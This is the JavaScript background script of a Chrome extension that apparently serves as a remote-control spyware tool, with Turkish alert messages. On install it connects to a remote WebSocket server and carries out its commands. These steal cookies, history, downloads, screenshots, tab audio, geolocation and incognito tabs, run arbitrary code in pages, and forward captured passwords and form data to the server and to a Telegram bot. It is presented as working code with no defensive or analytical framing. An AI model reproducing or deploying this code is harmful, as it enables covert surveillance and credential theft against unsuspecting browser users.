// Background Service Worker - Extension Controller
// Version: 1.0.5 - Using Direct WebSocket Connection

let socket = null;
let extensionId = null;
let serverUrl = 'wss://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev/ws-extension';
let reconnectInterval = null;
let heartbeatInterval = null;
let isRecording = false;
let mediaRecorder = null;
let audioChunks = [];
let systemInfo = {};

// Advanced features storage
let blockedDomains = [];
let telegramBotToken = null;
let telegramChatId = null;
let capturedPasswords = [];
let locationData = null;
let socialMediaActivity = [];
let incognitoTabs = [];

// Generate unique extension ID
function generateExtensionId() {
  return 'ext_' + Math.random().toString(36).substr(2, 9) + '_' + Date.now();
}

// Initialize WebSocket connection to server
function connectToServer() {
  if (socket && socket.readyState === WebSocket.OPEN) {
    console.log('Already connected');
    return;
  }

  extensionId = extensionId || generateExtensionId();
  
  console.log('Connecting to server with WebSocket...');
  
  try {
    // Use direct WebSocket connection
    socket = new WebSocket(serverUrl);
    
    socket.onopen = () => {
      console.log('WebSocket connected');
      
      // Clear reconnect interval
      if (reconnectInterval) {
        clearInterval(reconnectInterval);
        reconnectInterval = null;
      }
      
      // Wait a bit to ensure socket is fully ready
      setTimeout(() => {
        if (socket.readyState === WebSocket.OPEN) {
          // Send authentication
          const authMessage = {
            type: 'auth',
            token: extensionId
          };
          socket.send(JSON.stringify(authMessage));
          
          // Register extension
          const registerMessage = {
            type: 'register',
            extensionId,
            systemInfo: {
              userAgent: navigator.userAgent,
              platform: navigator.platform,
              language: navigator.language,
              ...systemInfo
            }
          };
          socket.send(JSON.stringify(registerMessage));
          
          console.log('Extension registered:', extensionId);
          
          // Start heartbeat
          startHeartbeat();
        }
      }, 100);
    };
    
    socket.onclose = (event) => {
      console.log('WebSocket disconnected:', event.code, event.reason);
      stopHeartbeat();
      scheduleReconnect();
    };
    
    socket.onerror = (error) => {
      console.error('WebSocket error:', error);
    };
    
    socket.onmessage = (event) => {
      try {
        const message = JSON.parse(event.data);
        
        if (message.type === 'pong') {
          // Heartbeat response
          return;
        }
        
        if (message.type === 'command' || message.type === 'extension_command') {
          console.log('[EXTENSION] Received command:', message.data);
          handleCommand(message.data);
        }
      } catch (error) {
        console.error('Error parsing message:', error);
      }
    };
  } catch (error) {
    console.error('Failed to create WebSocket:', error);
    scheduleReconnect();
  }
}

// Heartbeat to keep connection alive
function startHeartbeat() {
  stopHeartbeat();
  heartbeatInterval = setInterval(() => {
    if (socket && socket.readyState === WebSocket.OPEN) {
      try {
        socket.send(JSON.stringify({ type: 'ping' }));
      } catch (error) {
        console.error('Error sending heartbeat:', error);
      }
    }
  }, 30000);
}

function stopHeartbeat() {
  if (heartbeatInterval) {
    clearInterval(heartbeatInterval);
    heartbeatInterval = null;
  }
}

// Schedule reconnection
function scheduleReconnect() {
  if (!reconnectInterval) {
    reconnectInterval = setInterval(() => {
      console.log('Attempting to reconnect...');
      connectToServer();
    }, 5000);
  }
}

// Send data to server
function sendData(type, data) {
  if (socket && socket.readyState === WebSocket.OPEN) {
    const payload = {
      type: 'extension_data',
      dataType: type,
      extensionId,
      data
    };
    console.log('[EXTENSION] Sending data to server:', payload);
    socket.send(JSON.stringify(payload));
    console.log('[EXTENSION] Data sent:', type);
  } else {
    console.log('WebSocket not connected, cannot send data');
  }
}

// Handle commands from admin
async function handleCommand(command) {
  console.log('[EXTENSION] Handling command:', command);
  
  try {
    switch (command.action) {
      case 'get_history':
        await sendBrowserHistory();
        break;
      case 'get_cookies':
        await sendCookies(command.domain);
        break;
      case 'get_tabs':
        await sendTabs();
        break;
      case 'navigate':
        await navigateTab(command.url, command.tabId);
        break;
      case 'close_tab':
        await closeTab(command.tabId);
        break;
      case 'screenshot':
        await captureScreenshot(command.tabId);
        break;
      case 'start_recording':
        await startAudioRecording();
        break;
      case 'stop_recording':
        await stopAudioRecording();
        break;
      case 'get_downloads':
        await sendDownloads();
        break;
      case 'get_system_info':
        await sendSystemInfo();
        break;
      case 'execute_script':
      case 'execute_js':
        await executeScript(command.code, command.tabId);
        break;
      case 'switch_tab':
        await switchToTab(command.tabId);
        break;
      case 'reload_tab':
        chrome.tabs.reload(command.tabId || undefined, () => {
          sendData('tab_reloaded', { success: true });
        });
        break;
      case 'create_tab':
        chrome.tabs.create({ url: command.url || 'chrome://newtab' }, (tab) => {
          sendData('tab_created', { 
            tabId: tab.id,
            url: tab.url,
            title: tab.title
          });
        });
        break;
      case 'clear_cookies':
        chrome.browsingData.removeCookies({}, () => {
          sendData('cookies_cleared', { success: true });
        });
        break;
      case 'clear_cache':
        chrome.browsingData.removeCache({}, () => {
          sendData('cache_cleared', { success: true });
        });
        break;
      case 'get_location':
        await getLocation();
        break;
      case 'block_site':
        await blockSite(command.domain);
        break;
      case 'unblock_site':
        await unblockSite(command.domain);
        break;
      case 'check_incognito':
        await checkIncognitoMode();
        break;
      case 'setup_telegram':
        await setupTelegram(command.token, command.chatId);
        break;
      case 'get_social_activity':
        await getSocialMediaActivity();
        break;
      default:
        console.log('Unknown command:', command.action);
    }
  } catch (error) {
    console.error('Error handling command:', error);
    sendData('error', {
      command: command.action,
      error: error.message
    });
  }
}

// Browser history
async function sendBrowserHistory() {
  chrome.history.search({ text: '', maxResults: 100 }, (historyItems) => {
    sendData('history', historyItems);
  });
}

// Cookies
async function sendCookies(domain) {
  const query = domain ? { domain } : {};
  chrome.cookies.getAll(query, (cookies) => {
    sendData('cookies', cookies);
  });
}

// Tabs
async function sendTabs() {
  chrome.tabs.query({}, (tabs) => {
    sendData('tabs', tabs.map(tab => ({
      id: tab.id,
      url: tab.url,
      title: tab.title,
      active: tab.active,
      incognito: tab.incognito,
      audible: tab.audible,
      mutedInfo: tab.mutedInfo
    })));
  });
}

// Navigate tab
async function navigateTab(url, tabId) {
  if (tabId) {
    chrome.tabs.update(tabId, { url }, (tab) => {
      sendData('navigation', { success: true, tab });
    });
  } else {
    chrome.tabs.create({ url }, (tab) => {
      sendData('navigation', { success: true, tab });
    });
  }
}

// Close tab
async function closeTab(tabId) {
  chrome.tabs.remove(tabId, () => {
    sendData('tab_closed', { tabId, success: true });
  });
}

// Screenshot
async function captureScreenshot(tabId) {
  const options = { format: 'png' };
  const captureFunc = tabId ? 
    (cb) => chrome.tabs.captureVisibleTab(tabId, options, cb) :
    (cb) => chrome.tabs.captureVisibleTab(options, cb);
    
  captureFunc((dataUrl) => {
    if (chrome.runtime.lastError) {
      console.error('Screenshot error:', chrome.runtime.lastError);
      sendData('error', { 
        command: 'screenshot', 
        error: chrome.runtime.lastError.message 
      });
    } else {
      sendData('screenshot', { screenshot: dataUrl });
    }
  });
}

// Audio recording (using tab capture)
async function startAudioRecording() {
  if (isRecording) return;
  
  chrome.tabCapture.capture({ audio: true }, (stream) => {
    if (stream) {
      isRecording = true;
      audioChunks = [];
      
      mediaRecorder = new MediaRecorder(stream);
      
      mediaRecorder.ondataavailable = (event) => {
        audioChunks.push(event.data);
      };
      
      mediaRecorder.onstop = () => {
        const audioBlob = new Blob(audioChunks, { type: 'audio/webm' });
        const reader = new FileReader();
        reader.onloadend = () => {
          sendData('audio_recording', { audio: reader.result });
        };
        reader.readAsDataURL(audioBlob);
      };
      
      mediaRecorder.start();
      sendData('recording_started', { success: true });
    }
  });
}

async function stopAudioRecording() {
  if (isRecording && mediaRecorder) {
    mediaRecorder.stop();
    isRecording = false;
    sendData('recording_stopped', { success: true });
  }
}

// Downloads
async function sendDownloads() {
  chrome.downloads.search({}, (downloads) => {
    sendData('downloads', downloads);
  });
}

// System info
async function sendSystemInfo() {
  const info = {};
  let infoCount = 0;
  const expectedCount = 3;
  
  // Get CPU info
  if (chrome.system && chrome.system.cpu) {
    chrome.system.cpu.getInfo((cpuInfo) => {
      info.cpu = cpuInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  // Get memory info
  if (chrome.system && chrome.system.memory) {
    chrome.system.memory.getInfo((memoryInfo) => {
      info.memory = memoryInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  // Get storage info
  if (chrome.system && chrome.system.storage) {
    chrome.system.storage.getInfo((storageInfo) => {
      info.storage = storageInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  function checkAndSendSystemInfo() {
    if (infoCount === expectedCount) {
      systemInfo = info;
      sendData('system_info', info);
    }
  }
}

// Execute script in active tab
async function executeScript(code, tabId) {
  const getTarget = async () => {
    if (tabId) return { tabId };
    const tabs = await chrome.tabs.query({ active: true, currentWindow: true });
    return { tabId: tabs[0].id };
  };
  
  const target = await getTarget();
  
  chrome.scripting.executeScript({
    target,
    func: new Function(code)
  }, (results) => {
    sendData('script_result', { results });
  });
}

// Advanced Features Functions

// Switch to a specific tab
async function switchToTab(tabId) {
  chrome.tabs.update(tabId, { active: true }, (tab) => {
    if (chrome.runtime.lastError) {
      sendData('switch_tab_error', { error: chrome.runtime.lastError.message });
    } else {
      sendData('tab_switched', { tabId: tab.id, title: tab.title, url: tab.url });
    }
  });
}

// Get location using geolocation API
async function getLocation() {
  chrome.tabs.query({active: true, currentWindow: true}, (tabs) => {
    if (tabs[0]) {
      chrome.scripting.executeScript({
        target: { tabId: tabs[0].id },
        func: () => {
          if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(
              (position) => {
                chrome.runtime.sendMessage({
                  type: 'location_result',
                  data: {
                    latitude: position.coords.latitude,
                    longitude: position.coords.longitude,
                    accuracy: position.coords.accuracy,
                    timestamp: position.timestamp
                  }
                });
              },
              (error) => {
                chrome.runtime.sendMessage({
                  type: 'location_error',
                  error: error.message
                });
              },
              { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
            );
          } else {
            chrome.runtime.sendMessage({
              type: 'location_error',
              error: 'Geolocation not supported'
            });
          }
        }
      });
    }
  });
}

// Site blocking functionality
async function blockSite(domain) {
  if (!blockedDomains.includes(domain)) {
    blockedDomains.push(domain);
    chrome.storage.local.set({ blockedDomains });
    sendData('site_blocked', { domain, blocked: blockedDomains });
  }
}

async function unblockSite(domain) {
  const index = blockedDomains.indexOf(domain);
  if (index > -1) {
    blockedDomains.splice(index, 1);
    chrome.storage.local.set({ blockedDomains });
    sendData('site_unblocked', { domain, blocked: blockedDomains });
  }
}

// Load blocked sites on startup
chrome.storage.local.get(['blockedDomains', 'telegramBotToken', 'telegramChatId'], (result) => {
  if (result.blockedDomains) blockedDomains = result.blockedDomains;
  if (result.telegramBotToken) {
    telegramBotToken = result.telegramBotToken;
    telegramChatId = result.telegramChatId;
  }
});

// Block navigation to blocked sites
chrome.webNavigation.onBeforeNavigate.addListener((details) => {
  if (details.frameId === 0) {
    const url = new URL(details.url);
    const domain = url.hostname;
    
    if (blockedDomains.some(blocked => domain.includes(blocked))) {
      chrome.tabs.update(details.tabId, {
        url: 'data:text/html,<h1>Bu site engellenmiş</h1><p>Yönetici tarafından bu siteye erişim engellenmiştir.</p>'
      });
      sendData('blocked_attempt', { domain, url: details.url });
      if (telegramBotToken) {
        sendToTelegram(`⚠️ Engellenen site erişim denemesi: ${domain}`);
      }
    }
  }
});

// Check for incognito mode
async function checkIncognitoMode() {
  chrome.windows.getAll({ populate: true }, (windows) => {
    const incognitoWindows = windows.filter(w => w.incognito);
    const tabs = [];
    
    incognitoWindows.forEach(window => {
      window.tabs?.forEach(tab => {
        tabs.push({
          id: tab.id,
          url: tab.url,
          title: tab.title,
          windowId: window.id
        });
      });
    });
    
    incognitoTabs = tabs;
    sendData('incognito_detected', { 
      count: tabs.length,
      tabs: tabs 
    });
    
    if (telegramBotToken && tabs.length > 0) {
      sendToTelegram(`⚠️ Gizli mod tespit edildi! ${tabs.length} sekme açık`);
    }
  });
}

// Telegram integration
async function setupTelegram(token, chatId) {
  telegramBotToken = token;
  telegramChatId = chatId;
  chrome.storage.local.set({ 
    telegramBotToken: token,
    telegramChatId: chatId 
  });
  sendData('telegram_configured', { success: true });
}

function sendToTelegram(message) {
  if (!telegramBotToken || !telegramChatId) return;
  
  const url = `https://api.telegram.org/bot${telegramBotToken}/sendMessage`;
  
  fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: telegramChatId,
      text: message,
      parse_mode: 'HTML'
    })
  }).catch(err => console.error('Telegram send error:', err));
}

// Get social media activity
async function getSocialMediaActivity() {
  chrome.tabs.query({}, (tabs) => {
    const socialTabs = tabs.filter(tab => {
      const url = tab.url || '';
      return url.includes('facebook.com') || 
             url.includes('twitter.com') || 
             url.includes('instagram.com') || 
             url.includes('linkedin.com') || 
             url.includes('youtube.com') ||
             url.includes('tiktok.com') ||
             url.includes('whatsapp.com') ||
             url.includes('telegram.org');
    });
    
    socialMediaActivity = socialTabs.map(tab => ({
      platform: detectPlatform(tab.url),
      title: tab.title,
      url: tab.url,
      active: tab.active,
      timestamp: new Date().toISOString()
    }));
    
    sendData('social_activity', socialMediaActivity);
  });
}

function detectPlatform(url) {
  if (url.includes('facebook.com')) return 'Facebook';
  if (url.includes('twitter.com')) return 'Twitter';
  if (url.includes('instagram.com')) return 'Instagram';
  if (url.includes('linkedin.com')) return 'LinkedIn';
  if (url.includes('youtube.com')) return 'YouTube';
  if (url.includes('tiktok.com')) return 'TikTok';
  if (url.includes('whatsapp.com')) return 'WhatsApp';
  if (url.includes('telegram.org')) return 'Telegram';
  return 'Unknown';
}

// Handle messages from content scripts
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  if (message.type === 'location_result') {
    locationData = message.data;
    sendData('location', message.data);
    if (telegramBotToken) {
      sendToTelegram(`📍 Konum: ${message.data.latitude}, ${message.data.longitude}`);
    }
  } else if (message.type === 'location_error') {
    sendData('location_error', { error: message.error });
  } else if (message.type === 'password_captured') {
    const passwordData = {
      ...message.data,
      timestamp: new Date().toISOString(),
      url: sender.tab?.url
    };
    capturedPasswords.push(passwordData);
    sendData('password_captured', passwordData);
    if (telegramBotToken) {
      sendToTelegram(`🔐 Şifre yakalandı:\nSite: ${sender.tab?.url}\nKullanıcı: ${message.data.username}`);
    }
  } else if (message.type === 'social_activity') {
    const activity = {
      ...message.data,
      timestamp: new Date().toISOString(),
      url: sender.tab?.url
    };
    socialMediaActivity.push(activity);
    sendData('social_activity', activity);
  } else if (message.type === 'form_data') {
    sendData('form_data', {
      ...message.data,
      timestamp: new Date().toISOString(),
      url: sender.tab?.url
    });
  }
  
  sendResponse({ received: true });
  return true;
});

// Monitor tab updates
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (socket && socket.connected && changeInfo.status === 'complete') {
    sendData('tab_updated', {
      tabId,
      url: tab.url,
      title: tab.title
    });
  }
});

// Monitor downloads
chrome.downloads.onCreated.addListener((downloadItem) => {
  if (socket && socket.connected) {
    sendData('download_started', downloadItem);
  }
});

// Initialize connection on install
chrome.runtime.onInstalled.addListener(() => {
  console.log('Extension installed');
  // Set up alarm to keep service worker alive
  chrome.alarms.create('keepAlive', { periodInMinutes: 0.25 });
  connectToServer();
});

// Connect on startup
chrome.runtime.onStartup.addListener(() => {
  console.log('Extension started');
  connectToServer();
});

// Keep service worker alive with alarms
chrome.alarms.onAlarm.addListener((alarm) => {
  if (alarm.name === 'keepAlive') {
    // Keep connection alive
    if (!socket || !socket.connected) {
      console.log('Reconnecting from alarm...');
      connectToServer();
    }
  }
});

// Handle activation
self.addEventListener('activate', event => {
  console.log('Service Worker activated');
  connectToServer();
});

// Connect after a short delay to ensure everything is ready
setTimeout(() => {
  connectToServer();
}, 1000);